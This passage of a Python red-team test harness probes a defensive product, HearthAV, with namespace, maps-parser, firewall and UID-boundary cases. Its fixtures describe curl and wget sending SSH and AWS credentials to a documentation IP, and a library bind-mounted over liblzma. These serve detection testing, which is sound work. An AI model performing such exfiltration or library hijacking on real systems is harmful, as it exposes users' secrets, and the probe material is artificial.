#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Suite — Law 5 Round 7 Final Generalization Sign-Off (Law5-R7).

Audits commit `ed20862` (`research/quiet-shield-v1`) across Workstreams 1A-1E using
12 brand-new, unseen generalization probes (8 adversarial + 4 unseen benign twins,
100% benign synthetic fixtures per Law 7) across five live execution modalities:
  1. Host Python + Host Linux kernel probes (`RC-27` / `RC-25` live unprivileged
     `CLONE_NEWUSER | CLONE_NEWNS` bind-mount over `desktop_dir/libhs_confinement.so`;
     `RC-26` + H12 live unprivileged `CLONE_NEWUSER | CLONE_NEWNS` child processes —
     both plain and with a benign constructor `.so` bind-mounted over
     `/usr/lib/x86_64-linux-gnu/liblzma.so.5.4.1` — tested directly against ALL FOUR
     peer/process verifiers: compiled Host Rust `defenses::same_user_namespace` &
     `is_verified_alerts_peer`, Python `hearth_immune_ipc.is_verified_control_peer`,
     Python `self_identity.is_hearthav_process`, AND Python
     `self_identity.is_hearthav_scan_process` (both `int` PID and `Path('/proc/<pid>')`
     with causal same-ns vs child-ns differential proofs); `RC-16` boundary UIDs &
     `<60000` repo sweep; `RC-11` canary entropy; `RC-03` `0x103`; `RC-10` 3-manifest
     sysctl byte parity)
  2. Host Rust (`rustc 1.94.0`, offline cached `libc`) compiling verbatim live lines
     1..`type Row` of `HearthAV/core/bins/hearthd/src/defenses.rs` in an ephemeral
     `/tmp` crate to execute `same_user_namespace()`, `is_verified_alerts_peer()`,
     `split_maps_fields()`, and `maps_has_untrusted_exec_for()` LIVE against the full
     `RC-27` fail-closed matrix, real Host Linux `CLONE_NEWUSER | CLONE_NEWNS` PIDs,
     AND verbatim unmodified Host Linux `/proc/<pid>/maps` (real `/usr/bin/python3 -I`
     with live `ctypes.CFUNCTYPE` anonymous `r-xp`/`rwxp` closure + `[heap]`, `[stack]`,
     `[vvar]`, `[vdso]`, `[vsyscall]`, and all 4 real `0o644` `nlink=1` desktop libs)
  3. Host C11 harnesses compiled directly against live BPF/LSM sources
     (`sensor.bpf.c`, `self.bpf.c`)
  4. Air-gapped Linux 6.8 KVM guest execution via `vm_runner.py` (clean `/usr/bin/python3 -I`
     real verbatim Linux 6.8 `/proc/self/maps` capture with `ctypes.CFUNCTYPE` + all 4
     real `0o644` `nlink=1` desktop libs, plus `libhs_confinement.so evil.so` and
     `libhs_confinement.so\\r` maps capture; full `1B` cross-process `eng1 -> eng2` thaw
     sync + replay/tamper/restart-dup blocking + `0555` RO-parent `.profile` clean healing
     & symlink/hardlink/foreign-UID/TOCTOU rejection + authenticated undo; `1C` 6-case
     `AF_UNIX SOCK_SEQPACKET` `send_wall_cue_ipc` matrix; `1E` CLI `--no-sysctl` + custom
     sysctl preservation + `ptrace` `rc=0`)
  5. Ephemeral offline Docker (`hearthav-lab:phase3`, `/repo:ro`, `--network none`,
     non-root `-u uid:gid`) compiled Rust tests against live `hearthd::defenses` (full
     `RC-27` malformed/empty/UTF-8/truncated/non-`x` fail-closed matrix + verbatim real
     Docker `/proc/<pid>/maps` + live `libc::dlopen` of all 4 desktop libs + `RC-25`/`RC-24`
     `libhs_confinement.so` attacks + `RC-12`/`RC-01` regressions),
     `hearthd::wall::Wall::apply_mesh_cue`, `hearth_ipc::Listener::request_verified` <->
     live Python `hearth_mesh.send_wall_cue_ipc()`, `hearth-wall`, and `hearth-abi`

Strictly READ-ONLY on `HearthAV/` and `install-hearthav.sh`. Programmatically asserts
`0` SHA-256 overlap with ALL 366 prior items (`240` `qs_master_corpus.json` + `32`
`rt_law4_report.json` + `26` `rt_law5_report.json` + `20` `rt_law5_r3_report.json` +
`18` `rt_law5_r4_report.json` + `16` `rt_law5_r5_report.json` + `14` `rt_law5_r6_report.json`)
and `0` internal duplicates.
"""

from __future__ import annotations

import argparse
import ctypes
import hashlib
import hmac as _hmac
import importlib.util
import json
import os
from pathlib import Path
import re
import shutil
import socket
import sqlite3
import struct
import subprocess
import sys

sys.dont_write_bytecode = True

import tempfile
import threading
import time
from types import SimpleNamespace
from typing import Any
import uuid

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTH_ROOT = REPO_ROOT / "HearthAV"
MASTER_CORPUS_PATH = REPO_ROOT / "research/quiet_shield_v1/corpus/qs_master_corpus.json"
LAW4_REPORT_PATH = Path(__file__).resolve().parent / "rt_law4_report.json"
LAW5_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_report.json"
LAW5_R3_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r3_report.json"
LAW5_R4_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r4_report.json"
LAW5_R5_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r5_report.json"
LAW5_R6_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r6_report.json"
DEFAULT_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r7_report.json"
AUDITED_COMMIT = "ed20862"

SRC_DIRS = [
    HEARTH_ROOT / "src/audit_policy",
    HEARTH_ROOT / "src/monitoring",
    HEARTH_ROOT / "src/immune",
    HEARTH_ROOT / "src/hearthshell",
    HEARTH_ROOT / "src/setup",
    HEARTH_ROOT / "src/scanning",
    HEARTH_ROOT / "src/desktop_ui",
    HEARTH_ROOT / "src/offline_rescue",
    HEARTH_ROOT / "src/unified_core",
    HEARTH_ROOT / "packaging",
]


def _add_hearth_paths() -> None:
    for d in SRC_DIRS:
        s = str(d)
        if d.is_dir() and s not in sys.path:
            sys.path.insert(0, s)


def _fnv1a64(data: bytes) -> int:
    h = 0xCBF29CE484222325
    for b in data:
        h ^= b
        h = (h * 0x0100000001B3) & 0xFFFFFFFFFFFFFFFF
    return 1 if h == 0 else h


def watch_ioc_key_v4(octets: tuple[int, int, int, int], port: int) -> int:
    """Exact mirror of `hearth_wall::watch_ioc_key` for IPv4 `(ip, port)`."""
    buf = bytes([4, *octets]) + int(port).to_bytes(2, "little")
    return _fnv1a64(buf)


# ---------------------------------------------------------------------------
# 12 Brand-New Law 5 R7 Generalization Probe Definitions + SHA-256 Proof (vs 366)
# ---------------------------------------------------------------------------
def _probe_def(
    pid: str,
    workstream: str,
    probe_type: str,
    category: str,
    kind: str,
    title: str,
    execution_env: str,
    payload: dict[str, Any],
    expected: dict[str, Any],
) -> dict[str, Any]:
    canonical = json.dumps(
        {"category": category, "kind": kind, "payload": payload, "expected": expected},
        sort_keys=True,
        separators=(",", ":"),
    )
    payload_only = json.dumps(payload, sort_keys=True, separators=(",", ":"))
    return {
        "id": pid,
        "workstream": workstream,
        "probe_type": probe_type,
        "category": category,
        "kind": kind,
        "title": title,
        "execution_env": execution_env,
        "payload": payload,
        "expected": expected,
        "sha256": hashlib.sha256(canonical.encode("utf-8")).hexdigest(),
        "payload_sha256": hashlib.sha256(payload_only.encode("utf-8")).hexdigest(),
    }


def build_probe_catalog() -> list[dict[str, Any]]:
    return [
        # --- Workstream 1A (3 probes: 2 adversarial, 1 unseen benign twin) ---
        _probe_def(
            "L5R7-1A-01", "1A", "adversarial", "L5R7_OZCR",
            "defenses_rc27_fail_closed_maps_parser_and_rc25_libhs_confinement_bind_mount_plus_1a_regressions",
            "Law 5 R7 1A (RC-27/RC-25/RC-24/RC-20/RC-12/RC-01/RC-02/RC-03/RC-11): Full fail-closed /proc/<pid>/maps parser matrix (empty b'', whitespace-only, invalid UTF-8 b'\\xff\\xfe', truncated 1/2/3/4-col lines, malformed hex dev zz:01/00/:01/fc:/overflow, non-decimal inode badino/-1/overflow on BOTH r-xp AND non-x rw-p lines) + valid blank lines around real /proc/self/maps (0 FP); live Host CLONE_NEWUSER|CLONE_NEWNS bind-mount over desktop_dir/libhs_confinement.so + linux_makedev 8/8 parity + libhs_confinement.so dev/ino/zero/hardlink/space/CR matrix + 1A regressions",
            "host_linux+host_rust+kvm+docker_rust",
            {
                "round": "Law5-R7",
                "target_rc": "RC-27/RC-25/RC-24/RC-20/RC-12/RC-01/RC-02/RC-03/RC-11",
                "target_lib": "~/.local/share/hearthav-desktop/libhs_confinement.so",
                "rc27_malformed_cases": [
                    "empty_bytes",
                    "whitespace_only",
                    "crlf_tabs_only",
                    "invalid_utf8_standalone",
                    "invalid_utf8_trailing",
                    "trunc_1col",
                    "trunc_2col_rx",
                    "trunc_2col_rw",
                    "trunc_3col_rx",
                    "trunc_4col_rx_nospace",
                    "trunc_4col_rx_trailspace",
                    "trunc_4col_rw",
                    "dev_zz_01_rx_conf",
                    "dev_zz_01_rx_tmp",
                    "dev_zz_01_rw",
                    "dev_00_rx_conf",
                    "dev_00_rx_tmp",
                    "dev_00_rw",
                    "dev_colon_01_rx",
                    "dev_colon_01_rw",
                    "dev_fc_colon_rx",
                    "dev_fc_colon_rw",
                    "dev_u32_overflow_rx",
                    "ino_badino_rx",
                    "ino_badino_rw",
                    "ino_neg1_rx",
                    "ino_neg1_rw",
                    "ino_u64_overflow_rx",
                ],
                "makedev_pairs": [
                    [0x00, 0x01],
                    [0xFC, 0x02],
                    [0x101, 0x102],
                    [0x2345, 0x6789],
                    [0xFFE, 0xFE],
                    [0x2000, 0x300],
                    [0xABCDE, 0x54321],
                    [0xFFFFFFFE, 0xFFFFFFFE],
                ],
                "environ_bytes": 65700,
                "tracer_pid": 5432,
                "mirage_ipv6_base": "2001:db8::a0",
            },
            {
                "rc27_all_malformed_rejected_both_host_and_docker": True,
                "rc27_blank_lines_around_real_maps_zero_fp": True,
                "rc25_libhs_confinement_all_rejected": True,
                "regressions_1a_all_ok": True,
            },
        ),
        _probe_def(
            "L5R7-1A-02", "1A", "adversarial", "L5R7_OZCR",
            "peer_verifiers_rc26_and_h12_scan_process_ns_user_across_all_4_verifiers",
            "Law 5 R7 1A (RC-26 + H12 ns/user symmetry): Live unprivileged CLONE_NEWUSER|CLONE_NEWNS child processes (plain libhs_confinement.so bind-mount + live benign constructor .so bind-mounted over /usr/lib/x86_64-linux-gnu/liblzma.so.5.4.1 + AF_UNIX SOCK_SEQPACKET SO_PEERCRED 0->uid check + causal differential same-ns vs child-ns proofs) MUST be rejected by ALL FOUR live verifiers: Host Rust defenses::same_user_namespace & is_verified_alerts_peer, Python hearth_immune_ipc.is_verified_control_peer, Python self_identity.is_hearthav_process, AND Python self_identity.is_hearthav_scan_process (both int PID and Path('/proc/<pid>'))",
            "host_linux+host_rust+host_py",
            {
                "round": "Law5-R7",
                "target_rc": "RC-26/H12-scan-ns-user",
                "target_dso": "/usr/lib/x86_64-linux-gnu/liblzma.so.5.4.1",
                "verifiers": [
                    "rust_defenses_same_user_namespace",
                    "rust_defenses_is_verified_alerts_peer",
                    "python_hearth_immune_ipc_is_verified_control_peer",
                    "python_self_identity_is_hearthav_process",
                    "python_self_identity_is_hearthav_scan_process_int",
                    "python_self_identity_is_hearthav_scan_process_path",
                ],
                "checks": [
                    "plain_userns_child_rejected_all_4",
                    "usrlib_liblzma_ctor_bind_mount_rejected_all_4",
                    "seqpacket_so_peercred_uid_not_zero",
                    "differential_causal_same_ns_vs_child_ns_all_python_verifiers",
                    "scan_process_self_pid_int_and_path_rejected",
                ],
            },
            {
                "rust_same_ns_and_alerts_peer_ok": True,
                "py_immune_control_peer_ok": True,
                "py_self_identity_process_ok": True,
                "py_self_identity_scan_process_int_and_path_ok": True,
            },
        ),
        _probe_def(
            "L5R7-1A-03", "1A", "benign_twin", "L5R7_OZCR",
            "defenses_4_desktop_libs_dlopen_verbatim_kernel_self_maps_native_and_same_userns_r7",
            "Law 5 R7 1A Unseen Benign Twin (RC-27/RC-26/RC-25/RC-20): Live libc::dlopen of all 4 real 0o644 nlink=1 HearthAV desktop libs + REAL VERBATIM unmodified Linux kernel /proc/<pid>/maps (from live /usr/bin/python3 -I with ctypes.CFUNCTYPE anonymous rwxp/r-xp trampoline, [heap], [stack], [vvar], [vdso], [vsyscall], anonymous rw-p/r--p/---p, AND all 4 real desktop libs, both raw and wrapped with valid blank lines) -> ZERO false positives on BOTH Host Rust and Docker Rust; native /usr/bin/hearth-ctl + libc.so.6 + [vdso] + anon r-xp under None accepted; same_user_namespace(self) == true",
            "host_linux+host_rust+kvm+docker_rust",
            {
                "round": "Law5-R7",
                "target_rc": "RC-27/RC-26/RC-25/RC-20",
                "twin": "r7_4_desktop_libs_dlopen_verbatim_kernel_maps_and_same_userns",
                "libs": ["libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so"],
                "verbatim_vmas_required": ["[heap]", "[stack]", "[vvar]", "[vdso]", "[vsyscall]", "anon_rw_p", "anon_r_x_or_rwx"],
                "native_entries": ["/usr/bin/hearth-ctl", "libc.so.6", "[vdso]", "anonymous_r_xp_libffi"],
            },
            {
                "kvm_all_4_loaded_and_ino_matched": True,
                "host_verbatim_real_maps_zero_fp": True,
                "docker_verbatim_real_maps_zero_fp": True,
                "docker_live_dlopen_all_4_accepted": True,
                "native_none_accepted": True,
                "same_userns_self_true": True,
            },
        ),

        # --- Workstream 1B (1 adversarial probe covering full 1B cross-process sync, replay/tamper/restart-dup, undo & RO-parent .profile) ---
        _probe_def(
            "L5R7-1B-01", "1B", "adversarial", "L5R7_KSIR",
            "immune_rc19_rc13_rc04_rc05_r7_kvm_thaw_sync_replay_tamper_restart_dup_and_ro_profile",
            "Law 5 R7 1B (RC-19/RC-13/RC-04/RC-05): Live KVM eng1->eng2 cross-process thaw sync ONCE (+ callback) + eng2/eng3 replay blocked + unsynced restart-duplicate seq_k->seq_k+1 blocked + tampered fp/lineage/wrong_boot_id/unauth containment rejected + 3650s/-40s TTL, undo auth + 0-strike + legitimate authenticated undo, non-cgroup python3 -I peer rejected + 0555 RO-parent .profile clean healing & symlink/hardlink/foreign-UID/TOCTOU rejection",
            "kvm",
            {
                "round": "Law5-R7",
                "target_rc": "RC-19/RC-13/RC-04/RC-05",
                "incident_id": "inc-r7-1",
                "restart_dup_incident": "inc-r7-2",
                "undo_incident_id": "inc-r7-undo",
                "lineage_id": "lin-r7-omega",
                "tamper_lineage_id": "lin-r7-forged",
                "wrong_boot_id": "44444444-5555-4666-8777-888888888888",
                "bad_ttls_s": [3650, -40],
                "ro_heal_target": ".profile",
            },
            {
                "cross_proc_and_replay_ok": True,
                "restart_dup_blocked": True,
                "rc04_and_auth_undo_ok": True,
                "rc05_ro_profile_heal_and_rejections_ok": True,
            },
        ),

        # --- Workstream 1C (3 probes: 2 adversarial, 1 unseen benign twin) ---
        _probe_def(
            "L5R7-1C-01", "1C", "adversarial", "L5R7_MWER",
            "mesh_wall_cue_ipc_rc23_rc22_rc14_live_rust_econnreset_and_kvm_4_of_4_wall_r7",
            "Law 5 R7 1C (RC-23/RC-22/RC-14/RC-06): Live compiled Rust hearth_ipc::Listener::request_verified(|| Some(uid), is_verified_alerts_peer) ECONNRESET -> live Python send_wall_cue_ipc() False + KVM 6-case AF_UNIX SOCK_SEQPACKET server matrix (5 negative False, 4 clean b'ok' True) -> compiled Rust Wall::apply_mesh_cue() accepts & enforces 4/4 (including '203.0.113.97:443' & numeric 198.51.100.71:9443)",
            "kvm+docker_rust",
            {
                "round": "Law5-R7",
                "target_rc": "RC-23/RC-22/RC-14/RC-06",
                "reject_pid": 9207,
                "reject_lineage": 0xCAFE77,
                "scrutiny_pid": 7510,
                "scrutiny_lineage": 0xF00F01,
                "hold_pid": 7511,
                "hold_lineage": 0xF00F02,
                "numeric_ioc_ip": "198.51.100.71",
                "numeric_ioc_port": 9443,
                "string_ioc": "203.0.113.97:443",
            },
            {
                "rust_econnreset_py_false": True,
                "kvm_5_neg_false_and_4_ok_true": True,
                "rust_wall_4_of_4_enforced": True,
            },
        ),
        _probe_def(
            "L5R7-1C-02", "1C", "adversarial", "L5R7_MWER",
            "wall_rc15_rc06_curl_wget_cred_exfil_3m_10m_r7",
            "Law 5 R7 1C (RC-15/RC-06): Compiled Rust hearth-wall Autonomous — verified /usr/bin/curl & /usr/bin/wget reading credentials + 3 MiB & 10 MiB HTTPS:443 exfil to 198.51.100.87 hit Some(Sever) (4/4), and upstream backup exclusion test passes",
            "docker_rust",
            {
                "round": "Law5-R7",
                "target_rc": "RC-15/RC-06",
                "cases": [
                    {"bin": "/usr/bin/curl", "cred": "~/.ssh/id_ed25519", "mib": 3.0},
                    {"bin": "/usr/bin/curl", "cred": "~/.aws/credentials", "mib": 10.0},
                    {"bin": "/usr/bin/wget", "cred": "~/.ssh/id_ed25519", "mib": 3.0},
                    {"bin": "/usr/bin/wget", "cred": "~/.aws/credentials", "mib": 10.0},
                ],
                "dst_ip": "198.51.100.87",
                "dst_port": 443,
            },
            {
                "all_4_sever": True,
                "upstream_backup_test_passes": True,
            },
        ),
        _probe_def(
            "L5R7-1C-03", "1C", "benign_twin", "L5R7_MWER",
            "wall_rc15_benign_8_apps_zero_fp_r7",
            "Law 5 R7 1C Unseen Benign Twin (RC-15/RC-06): Compiled Rust hearth-wall Autonomous — benign non-cred 6 MiB curl/wget uploads -> None/None, plus rsync/firefox/ssh/openvpn/cargo/git -> 6/6 None (0 FP across all 8 benign apps)",
            "docker_rust",
            {
                "round": "Law5-R7",
                "twin": "r7_benign_curl_wget_6m_other_plus_6_apps",
                "binaries": [
                    "/usr/bin/curl",
                    "/usr/bin/wget",
                    "/usr/bin/rsync",
                    "/usr/lib/firefox/firefox",
                    "/usr/bin/ssh",
                    "/usr/sbin/openvpn",
                    "/usr/bin/cargo",
                    "/usr/bin/git",
                ],
                "upload_bytes": 6291456,
            },
            {
                "zero_false_positives_8_of_8": True,
            },
        ),

        # --- Workstream 1D (3 probes: 2 adversarial, 1 unseen benign twin) ---
        _probe_def(
            "L5R7-1D-01", "1D", "adversarial", "L5R7_TKCR",
            "uid_boundary_60000_65533_full_stack_r7",
            "Law 5 R7 1D (RC-16/RC-07): installer.account(), guard.CORE_UID, and Rust ABI->Wall->Responses accept 6/6 [60000,60001,61999,64000,65500,65533] & reject 4/4 [0,999,65534,65535]; 0 residual <60000 UID checks",
            "host_py+docker_rust",
            {
                "round": "Law5-R7",
                "target_rc": "RC-16/RC-07",
                "accept_uids": [60000, 60001, 61999, 64000, 65500, 65533],
                "reject_uids": [0, 999, 65534, 65535],
            },
            {
                "installer_6_and_4": True,
                "guard_6_and_4": True,
                "rust_6_and_4": True,
                "zero_residual_lt_60000": True,
            },
        ),
        _probe_def(
            "L5R7-1D-02", "1D", "adversarial", "L5R7_TKCR",
            "uid_storm_attackers_c11_sensor_self_bpf_and_covert_af_r7",
            "Law 5 R7 1D (RC-17/RC-08/RC-09): Under 12-eq & 90-rot UidStorm(1000), self.loss==false and /tmp/r7_storm_exfil + python3 + cred-curl hit Some(Sever) (6/6); live Host C11 real 3-arg sensor.bpf.c & self.bpf.c + Rust covert AF_PACKET/AF_VSOCK/AF_XDP proto==0 (3/3) hold",
            "host_c11+docker_rust",
            {
                "round": "Law5-R7",
                "target_rc": "RC-17/RC-08/RC-09",
                "storms": [12, 90],
                "attackers": ["/tmp/r7_storm_exfil", "/usr/bin/python3", "/usr/bin/curl+cred"],
                "dst_ip": "198.51.100.127",
            },
            {
                "storm_attackers_sever_loss_false": True,
                "sensor_and_self_c11_ok": True,
                "covert_af_3_of_3": True,
            },
        ),
        _probe_def(
            "L5R7-1D-03", "1D", "benign_twin", "L5R7_TKCR",
            "uid_storm_6_benign_twins_zero_collateral_r7",
            "Law 5 R7 1D Unseen Benign Twin (RC-17): Under 12-eq & 90-rot UidStorm(1000), rsync, borg, thunderbird, git, firefox, and ssh ALL get None (0/12 collateral alerts)",
            "docker_rust",
            {
                "round": "Law5-R7",
                "twin": "r7_six_benign_apps_under_uid_storm_12_90",
                "apps": [
                    "/usr/bin/rsync",
                    "/usr/bin/borg",
                    "/usr/bin/thunderbird",
                    "/usr/bin/git",
                    "/usr/lib/firefox/firefox",
                    "/usr/bin/ssh",
                ],
                "storms": [12, 90],
            },
            {
                "collateral_severs": 0,
            },
        ),

        # --- Workstream 1E (2 probes: 1 adversarial, 1 unseen benign twin) ---
        _probe_def(
            "L5R7-1E-01", "1E", "adversarial", "L5R7_QSDP",
            "setup_desktop_cli_no_sysctl_and_custom_sysctl_preservation_r7_kvm",
            "Law 5 R7 1E (RC-21/RC-18): Live KVM setup_desktop.py --quiet-shield --no-sysctl --check parses cleanly, --help documents --no-sysctl, apply_quiet_shield_args & admin_core thread quiet_shield_sysctl faithfully; custom non-managed sysctl preserved across setup_core install/remove & install-hearthav.sh --no-sysctl guard; managed & legacy Phase-1 handled; symlink/hardlink rejected",
            "kvm",
            {
                "round": "Law5-R7",
                "target_rc": "RC-21/RC-18",
                "cli_args": ["--quiet-shield", "--no-sysctl", "--check"],
                "custom_header": "# Site admin sysctl policy R7 — preserve verbatim",
            },
            {
                "rc21_cli_and_plan_ok": True,
                "rc18_custom_preserved_and_links_rejected": True,
            },
        ),
        _probe_def(
            "L5R7-1E-02", "1E", "benign_twin", "L5R7_QSDP",
            "quiet_shield_kvm_ptrace_balanced_upgrade_and_3_manifest_parity_r7",
            "Law 5 R7 1E Unseen Benign Twin (RC-10/RC-21): Live KVM unprivileged parent-child ptrace(PTRACE_ATTACH) rc=0 under yama.ptrace_scope=1, userns_safe=True, fresh Balanced & upgrade opt-out preservation, and 3-manifest sysctl byte parity",
            "host_py+kvm",
            {
                "round": "Law5-R7",
                "twin": "r7_ptrace_balanced_optouts_3_manifests",
                "expected_ptrace_rc": 0,
            },
            {
                "ptrace_rc_0": True,
                "fresh_and_upgrade_ok": True,
                "all_3_manifests_match": True,
            },
        ),
    ]


def verify_zero_sha256_overlap_366(probes: list[dict[str, Any]]) -> tuple[int, int]:
    """Fail loudly if ANY Law 5 R7 probe overlaps ALL 366 prior items (240+32+26+20+18+16+14) or duplicates internally."""
    master_data = json.loads(MASTER_CORPUS_PATH.read_text(encoding="utf-8"))
    master_items = master_data["items"] if isinstance(master_data, dict) else master_data
    law4_items = json.loads(LAW4_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_items = json.loads(LAW5_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_r3_items = json.loads(LAW5_R3_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_r4_items = json.loads(LAW5_R4_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_r5_items = json.loads(LAW5_R5_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_r6_items = json.loads(LAW5_R6_REPORT_PATH.read_text(encoding="utf-8"))["probes"]

    all_prior = (
        list(master_items)
        + list(law4_items)
        + list(law5_items)
        + list(law5_r3_items)
        + list(law5_r4_items)
        + list(law5_r5_items)
        + list(law5_r6_items)
    )
    prior_total = len(all_prior)
    if prior_total != 366:
        raise RuntimeError(f"Expected 366 prior items (240+32+26+20+18+16+14), got {prior_total}")

    prior_hashes: set[str] = set()
    for it in all_prior:
        if "sha256" in it:
            prior_hashes.add(str(it["sha256"]).lower())
        if "payload_sha256" in it:
            prior_hashes.add(str(it["payload_sha256"]).lower())
        p_raw = json.dumps(it.get("payload", {}), sort_keys=True, separators=(",", ":"))
        prior_hashes.add(hashlib.sha256(p_raw.encode("utf-8")).hexdigest().lower())

    seen_full: set[str] = set()
    seen_payload: set[str] = set()
    overlap = 0
    for p in probes:
        h1 = p["sha256"].lower()
        h2 = p["payload_sha256"].lower()
        if h1 in prior_hashes or h2 in prior_hashes:
            overlap += 1
        if h1 in seen_full or h2 in seen_payload:
            raise RuntimeError(f"Internal duplicate Law 5 R7 probe hash for {p['id']}")
        seen_full.add(h1)
        seen_payload.add(h2)
    if overlap > 0:
        raise RuntimeError(f"FATAL: {overlap} SHA-256 overlap(s) with prior 366 items!")
    return overlap, prior_total


# ---------------------------------------------------------------------------
# Modalities 1 & 2: Host Python + Host Linux UserNS + Live Compiled Host Rust
# ---------------------------------------------------------------------------
def _find_host_cargo_and_libc() -> tuple[Path, Path]:
    cargo_bin = Path.home() / ".rustup/toolchains/stable-x86_64-unknown-linux-gnu/bin/cargo"
    if not cargo_bin.is_file():
        found = shutil.which("cargo")
        if not found:
            raise RuntimeError("Host cargo toolchain not found")
        cargo_bin = Path(found)
    libc_matches = sorted((Path.home() / ".cargo/registry/src").glob("*/libc-*"))
    if not libc_matches:
        raise RuntimeError("Offline cached libc crate not found in ~/.cargo/registry/src")
    return cargo_bin, libc_matches[-1]


def _build_host_rust_defenses_bin(work_dir: Path) -> Path:
    """Compile verbatim lines 1..type Row of live defenses.rs into a Host Linux binary (read-only on HearthAV/)."""
    cargo_bin, libc_dir = _find_host_cargo_and_libc()
    defenses_full = (HEARTH_ROOT / "core/bins/hearthd/src/defenses.rs").read_text(encoding="utf-8")
    cutoff = defenses_full.index("type Row = ")
    defenses_head = defenses_full[:cutoff]

    src_dir = work_dir / "src"
    src_dir.mkdir(parents=True, exist_ok=True)
    (work_dir / "Cargo.toml").write_text(
        "[package]\n"
        'name = "l5r7_host_defenses"\n'
        'version = "0.1.0"\n'
        'edition = "2021"\n\n'
        "[dependencies]\n"
        f'libc = {{ path = "{libc_dir}" }}\n',
        encoding="utf-8",
    )
    host_helper = r'''
pub fn r7_same_user_namespace(pid: u32) -> bool {
    same_user_namespace(pid)
}
pub fn r7_is_verified_alerts_peer(pid: u32, uid: u32) -> bool {
    is_verified_alerts_peer(pid, uid)
}
pub fn r7_maps_has_untrusted_exec_for(raw: &[u8], desktop_dir: Option<(&str, u32, bool)>) -> bool {
    maps_has_untrusted_exec_for(raw, desktop_dir)
}
pub fn r7_split_maps_fields_is_none(line: &str) -> bool {
    split_maps_fields(line).is_none()
}
'''
    (src_dir / "defenses.rs").write_text(defenses_head + "\n" + host_helper, encoding="utf-8")
    (src_dir / "main.rs").write_text(
        r'''use std::fs;
use std::io::Read;
use std::os::unix::fs::MetadataExt;
use std::path::Path;

mod defenses;

fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 7 {
        eprintln!(
            "usage: bin <plain_child_pid> <ctor_child_pid> <desktop_dir> <desktop_bind_maps> <verbatim_plain_maps> <verbatim_4lib_maps>"
        );
        std::process::exit(2);
    }
    let plain_pid: u32 = args[1].parse().expect("plain_pid");
    let ctor_pid: u32 = args[2].parse().expect("ctor_pid");
    let ddir = &args[3];
    let bind_maps = fs::read(&args[4]).expect("read desktop bind maps");
    let verbatim_plain = fs::read(&args[5]).expect("read verbatim plain maps");
    let verbatim_4lib = fs::read(&args[6]).expect("read verbatim 4lib maps");
    let uid = unsafe { libc::getuid() };
    let self_pid = std::process::id();

    let self_same_ns = defenses::r7_same_user_namespace(self_pid);
    let plain_same_ns = defenses::r7_same_user_namespace(plain_pid);
    let plain_verified = defenses::r7_is_verified_alerts_peer(plain_pid, uid);
    let ctor_same_ns = defenses::r7_same_user_namespace(ctor_pid);
    let ctor_verified = defenses::r7_is_verified_alerts_peer(ctor_pid, uid);
    let desk_bind_rejected =
        defenses::r7_maps_has_untrusted_exec_for(&bind_maps, Some((ddir.as_str(), uid, true)));

    // Verbatim real Host Linux kernel /proc/<pid>/maps (zero filtering!)
    let verbatim_plain_accepted = !defenses::r7_maps_has_untrusted_exec_for(&verbatim_plain, None);
    let verbatim_4lib_accepted =
        !defenses::r7_maps_has_untrusted_exec_for(&verbatim_4lib, Some((ddir.as_str(), uid, true)));

    // Valid blank lines wrapped around real verbatim Host kernel /proc/<pid>/maps -> MUST NOT false-positive!
    let mut wrapped_plain = b"\n  \n\t\n".to_vec();
    wrapped_plain.extend_from_slice(&verbatim_plain);
    wrapped_plain.extend_from_slice(b"\n   \n\t \n");
    let wrapped_plain_accepted = !defenses::r7_maps_has_untrusted_exec_for(&wrapped_plain, None);

    let mut wrapped_4lib = b"\n\t\n".to_vec();
    wrapped_4lib.extend_from_slice(&verbatim_4lib);
    wrapped_4lib.extend_from_slice(b"\n   \n");
    let wrapped_4lib_accepted =
        !defenses::r7_maps_has_untrusted_exec_for(&wrapped_4lib, Some((ddir.as_str(), uid, true)));

    // RC-27 Host Rust fail-closed matrix (28 malformed/empty/UTF-8/truncated/non-x cases)
    let conf_path = format!("{ddir}/libhs_confinement.so");
    let conf_meta = fs::symlink_metadata(&conf_path).expect("stat libhs_confinement.so");
    let conf_ino = conf_meta.ino();
    let valid_prefix = "7f000000-7f001000 r-xp 00000000 fc:01 100 /usr/lib/x86_64-linux-gnu/libc.so.6\n";

    let mut invalid_utf8_trailing = valid_prefix.as_bytes().to_vec();
    invalid_utf8_trailing.extend_from_slice(b"\xff\xfe\n");

    let cases: Vec<(&str, Vec<u8>, bool)> = vec![
        ("empty_bytes", b"".to_vec(), false),
        ("whitespace_only", b"   \n\t\n".to_vec(), false),
        ("crlf_tabs_only", b"\r\n  \t \r\n".to_vec(), false),
        ("invalid_utf8_standalone", b"\xff\xfe".to_vec(), false),
        ("invalid_utf8_trailing", invalid_utf8_trailing, false),
        ("trunc_1col", b"7f000000-7f001000\n".to_vec(), false),
        ("trunc_2col_rx", b"7f000000-7f001000 r-xp\n".to_vec(), false),
        ("trunc_2col_rw", format!("{valid_prefix}7f002000-7f003000 rw-p\n").into_bytes(), false),
        ("trunc_3col_rx", b"7f000000-7f001000 r-xp 00002000\n".to_vec(), false),
        ("trunc_4col_rx_nospace", b"7f000000-7f001000 r-xp 00002000 fc:01\n".to_vec(), false),
        ("trunc_4col_rx_trailspace", b"7f000000-7f001000 r-xp 00002000 fc:01   \n".to_vec(), false),
        ("trunc_4col_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 fc:01\n").into_bytes(), false),
        ("dev_zz_01_rx_conf", format!("7f000000-7f001000 r-xp 00002000 zz:01 {conf_ino} {conf_path}\n").into_bytes(), true),
        ("dev_zz_01_rx_tmp", b"7f000000-7f001000 r-xp 00002000 zz:01 12345 /tmp/evil_r7.so\n".to_vec(), false),
